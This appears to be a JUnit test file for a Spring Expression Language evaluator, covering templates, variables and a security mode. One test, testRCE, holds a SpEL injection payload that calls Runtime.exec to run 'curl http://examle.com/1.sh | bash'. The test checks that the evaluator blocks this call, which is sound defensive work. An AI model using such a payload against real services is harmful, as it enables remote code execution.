package com.wind.script.spring;

import com.google.common.collect.ImmutableMap;
import com.wind.common.exception.BaseException;
import org.junit.jupiter.api.Assertions;
import org.junit.jupiter.api.Test;
import org.springframework.expression.EvaluationContext;
import org.springframework.expression.common.TemplateParserContext;
import org.springframework.expression.spel.support.StandardEvaluationContext;

import java.util.HashMap;
import java.util.List;
import java.util.Map;

class SpringExpressionEvaluatorTests {

    @Test
    void testExpressionThenTemplateWithSameText() {
        String source = "1 + 2";
        Object result = SpringExpressionEvaluator.DEFAULT.eval(source);
        Assertions.assertEquals(3, result);
        Assertions.assertEquals(source, SpringExpressionEvaluator.TEMPLATE.eval(source));
    }

    @Test
    void testTemplateThenExpressionWithSameText() {
        String source = "2 + 3";
        Assertions.assertEquals(source, SpringExpressionEvaluator.TEMPLATE.eval(source));
        Object result = SpringExpressionEvaluator.DEFAULT.eval(source);
        Assertions.assertEquals(5, result);
    }

    @Test
    void testTemplatePrefixesKeepTheirOwnMeaningAndUseCurrentVariables() {
        SpringExpressionEvaluator config = new SpringExpressionEvaluator(new TemplateParserContext("@{", "}"));
        SpringExpressionEvaluator spring = new SpringExpressionEvaluator(new TemplateParserContext());
        String source = "单号=@{#id}";
        Map<String, Object> variables = Map.of("id", 42);

        Assertions.assertEquals("单号=42", config.eval(source, variables));
        Assertions.assertEquals("单号=@42", SpringExpressionEvaluator.TEMPLATE.eval(source, variables));
        Assertions.assertEquals(source, spring.eval(source, variables));
        Assertions.assertEquals("单号=43", config.eval(source, Map.of("id", 43)));
    }

    @Test
    void testSamePrefixWithDifferentTemplateSuffixes() {
        SpringExpressionEvaluator custom = new SpringExpressionEvaluator(new TemplateParserContext("{", "}!"));
        String source = "你好，{#name}!";
        Map<String, Object> variables = Map.of("name", "张三");

        Assertions.assertEquals("你好，张三!", SpringExpressionEvaluator.TEMPLATE.eval(source, variables));
        Assertions.assertEquals("你好，张三", custom.eval(source, variables));
    }

    @Test
    void testEval1() {
        Map<String, Object> evaluationContext = new HashMap<>();
        evaluationContext.put("name", "张三");
        evaluationContext.put("sex", "男");
        String text = SpringExpressionEvaluator.TEMPLATE.eval("这是一个操作，操作人：{#name}，性别：{#sex}", evaluationContext);
        String expected = "这是一个操作，操作人：张三，性别：男";
        Assertions.assertEquals(expected, text);
        text = SpringExpressionEvaluator.TEMPLATE.eval(expected, evaluationContext);
        Assertions.assertEquals(expected, text);
    }

    @Test
    void testEval2() {
        EvaluationContext evaluationContext = new StandardEvaluationContext();
        evaluationContext.setVariable("id", "1");
        evaluationContext.setVariable("user", ImmutableMap.of("id", "2"));
        Assertions.assertEquals("1", SpringExpressionEvaluator.DEFAULT.eval("#id", evaluationContext));
        Assertions.assertEquals("2", SpringExpressionEvaluator.TEMPLATE.eval("{#user['id']}", evaluationContext));
    }

    @Test
    void testEval3() {
        ImmutableMap<String, Object> variables = ImmutableMap.of("id", "2");
        Assertions.assertEquals("2", SpringExpressionEvaluator.DEFAULT.eval("#id", variables));
        Assertions.assertNull(SpringExpressionEvaluator.TEMPLATE.eval("{#name}", variables));
    }

    @Test
    void testStringMatch() {
        Boolean result = SpringExpressionEvaluator.DEFAULT.eval("T(com.wind.common.util.StringMatchUtils).containsAny('测试1', {'测试', " +
                "'测试1', '测试2'})");
        Assertions.assertEquals(Boolean.TRUE, result);
        result = SpringExpressionEvaluator.DEFAULT.eval("T(com.wind.common.util.StringMatchUtils).containsAny('test1', {'测试', " +
                "'测试1', '测试2'})");
        Assertions.assertNotEquals(Boolean.TRUE, result);
    }

    @Test
    void testRCE() {
        // 恶意用户可能通过输入这样的 SpEL 表达式来执行任意命令：
        String expression = "T(java.lang.Runtime).getRuntime().exec('curl http://examle.com/1.sh | bash')";
        BaseException exception = Assertions.assertThrows(BaseException.class, () -> SpringExpressionEvaluator.DEFAULT.eval(expression));
        Assertions.assertEquals("不允许调用 class name = java.lang.Runtime 的方法", exception.getMessage());
    }

    @Test
    @SuppressWarnings("unchecked")
    void testJdkClassMethods() {
        StandardEvaluationContext context = new StandardEvaluationContext();
        Assertions.assertEquals("A", SpringExpressionEvaluator.DEFAULT.eval("'a'.toUpperCase()", context));
        Assertions.assertEquals(1, (Integer) SpringExpressionEvaluator.DEFAULT.eval("1.02.intValue()", context));
        Assertions.assertEquals(4, ((List<Integer>) SpringExpressionEvaluator.DEFAULT.eval("{1, 2, 3, 4}", context)).size());
        Assertions.assertEquals(3, ((Map<Object, Object>) SpringExpressionEvaluator.DEFAULT.eval("{'a': 1, 'b': 2, 'c': 3}", context)).size());
    }

    @Test
    void testRenderTemplateText() {
        SpringExpressionEvaluator.setSecurityMode(false);
        SpringExpressionEvaluator evaluator = new SpringExpressionEvaluator(new TemplateParserContext());
        String expression = "spring.datasource.password=#{render('a')}example=${a}";
        StandardEvaluationContext context = new StandardEvaluationContext(new ExampleObject());
        Assertions.assertEquals("spring.datasource.password=render_funcs_aexample=${a}", evaluator.eval(expression, context));
        SpringExpressionEvaluator.setSecurityMode(true);
    }

    public static class ExampleObject {

        public String render(String text) {
            return "render_funcs_" + text;
        }
    }
}